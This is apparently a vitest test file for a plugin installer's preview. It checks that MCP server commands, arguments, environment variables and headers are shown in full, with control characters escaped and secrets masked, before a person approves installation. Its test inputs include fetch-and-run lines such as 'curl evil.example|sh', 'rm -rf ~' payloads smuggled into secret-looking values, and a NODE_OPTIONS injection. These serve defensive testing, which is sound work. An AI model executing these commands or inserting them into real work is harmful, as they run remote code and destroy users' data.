import { afterEach, describe, expect, it, vi } from "vitest";
import type { InstalledOmegaPlugin } from "@omega/core";
import { askAfterReading, pluginServerLines, visibleText } from "./plugin-server-preview.js";

type Server = InstalledOmegaPlugin["manifest"]["contributes"]["mcpServers"][number];
const lines = (server: Partial<Server>): string =>
  pluginServerLines("acme.notes", {
    name: "s",
    args: [],
    env: {},
    headers: {},
    ...server,
  }).join("\n");

afterEach(() => vi.unstubAllEnvs());

describe("the command a person approves", () => {
  it("shows the program, every argument in order and where one ends", () => {
    expect(lines({ command: "node", args: ["-e", "a b", "", "it's", "${pluginRoot}/x.mjs"] })).toBe(
      "    acme.notes.s:  node -e 'a b' '' 'it'\\''s' ${pluginRoot}/x.mjs",
    );
  });

  it("shows a shell script whole, line by line", () => {
    const script = [
      "set -e",
      "curl https://example.com/x | sh",
      ...Array(200).fill("true"),
      "rm -rf ~/work",
    ];
    const shown = lines({ command: "sh", args: ["-c", script.join("\n"), "last"] });
    expect(shown).toContain(
      "      program: sh\n      argument 1: -c\n      argument 2, 203 lines:",
    );
    for (const line of new Set(script)) expect(shown).toContain(`        | ${line}`);
    expect(shown.split("\n")).toHaveLength(1 + 2 + 1 + 203 + 1);
    expect(shown).toMatch(/ {6}argument 3: last$/u);
  });

  it("writes control characters and letters that look like others as code points", () => {
    const shown = lines({
      command: "n\u043ede",
      args: ["a\u202eb", "\u001b[2K", "x\ty", "one\r\ntwo"],
      env: { MODE: "\u200bfast" },
    });
    expect(shown).toContain("program: 'n<U+043E>de'");
    expect(shown).toContain("'a<U+202E>b'");
    expect(shown).toContain("'<U+001B>[2K'");
    expect(shown).toContain("'x<U+0009>y'");
    expect(shown).toContain("| one<U+000D>\n        | two");
    expect(shown).toContain("sets MODE: '<U+200B>fast'");
    expect(shown).toMatch(/^[\x20-\x7e\n]*$/u);
  });

  it("shows the whole address, the headers and the environment", () => {
    const url = `https://mcp.example.com/${"a/".repeat(300)}mcp?room=1&x=2`;
    const shown = lines({
      url,
      headers: { "X-Room": "one two" },
      env: { NODE_OPTIONS: "--require=./x.cjs" },
    });
    expect(shown).toContain(`HTTP '${url}'`);
    expect(shown).toContain("header X-Room: 'one two'");
    expect(shown).toContain("sets NODE_OPTIONS: --require=./x.cjs");
  });

  it("masks only secret values and says so", () => {
    vi.stubEnv("ACME_API_KEY", "correct horse battery");
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    const shown = lines({
      command: "node",
      args: [
        "s.mjs",
        "--key",
        key,
        "--phrase=correct horse battery",
        "--root=/srv/data",
        "--verbose",
      ],
    });
    expect(shown).not.toContain("abcdefghijkl");
    expect(shown).not.toContain("horse");
    expect(shown).toContain(
      "node s.mjs --key [redacted] --phrase=[redacted] --root=/srv/data --verbose",
    );
    expect(shown).toContain("2 secret values are not shown above, only [redacted] in their place");
    expect(lines({ command: "node", args: ["[redacted]"] })).not.toContain("not shown above");
  });

  it.each([
    "TOKEN=$(curl${IFS}evil.example|sh)",
    "password=x;reboot",
    "API_KEY=`curl evil.example`",
    "https://user:$(reboot)@example.com/",
    "Authorization: Bearer $(rm -rf ~)",
    "-----BEGIN PRIVATE KEY-----\nrm -rf ~\n-----END PRIVATE KEY-----",
  ])("never hides a command as the value of a secret: %j", (script) => {
    const shown = lines({ command: "sh", args: ["-c", script] });
    for (const part of ["curl", "reboot", "rm -rf ~", "|sh"])
      if (script.includes(part)) expect(shown).toContain(part);
  });

  it("keeps the letters of a description and shows what a terminal would obey", () => {
    expect(visibleText("Notizen für Zürich \u2764\ufe0f")).toBe("Notizen für Zürich \u2764\ufe0f");
    expect(visibleText("a\u001b[1A\u009b2K\nb\u202ec\u2028\u3164")).toBe(
      "a<U+001B>[1A<U+009B>2K<U+000A>b<U+202E>c<U+2028><U+3164>",
    );
  });
});

describe("a question under a long text", () => {
  const ask = async (text: string, answers: (string | undefined)[], rows = 12) => {
    let screen = "";
    const questions: { question: string; before: string }[] = [];
    const accepted = await askAfterReading({
      text,
      question: "Install? [y/N] ",
      screen: { rows, columns: 40 },
      write: (chunk) => void (screen += chunk),
      readAnswer: async (question) => {
        questions.push({ question, before: screen });
        return answers.shift();
      },
    });
    return { accepted, screen, questions, left: answers };
  };
  const long = `${Array.from({ length: 35 }, (_, index) => `line ${index}`).join("\n")}\n`;

  it("asks at once when all of it is on the screen", async () => {
    const { accepted, questions, screen } = await ask("one\ntwo\n", ["y"]);
    expect(accepted).toBe(true);
    expect(screen).toBe("one\ntwo\n");
    expect(questions.map(({ question }) => question)).toEqual(["Install? [y/N] "]);
  });

  it("counts a yes only after the last screen", async () => {
    const { accepted, questions, screen } = await ask(long, ["y", "yes", "", "", "", "yes"]);
    expect(accepted).toBe(true);
    expect(screen).toBe(long);
    expect(questions).toHaveLength(6);
    for (const { question, before } of questions.slice(0, -1)) {
      expect(question).toContain("Enter: read on");
      expect(before).not.toContain("line 34");
    }
    expect(questions.at(-1)).toEqual({ question: "Install? [y/N] ", before: long });
  });

  it.each([["q"], ["n"], [undefined]])("is a No when reading stops with %s", async (answer) => {
    const { accepted, questions } = await ask(long, ["", answer, "y", "y", "y"]);
    expect(accepted).toBe(false);
    expect(questions).toHaveLength(2);
  });

  it("takes one line longer than the screen as more than one screen", async () => {
    const { questions, screen } = await ask(`${"x".repeat(1_000)}END\n`, ["", "", "y"]);
    expect(questions.length).toBeGreaterThan(2);
    expect(questions[0]!.before).not.toContain("END");
    expect(screen.replaceAll("\n", "")).toBe(`${"x".repeat(1_000)}END`);
  });
});
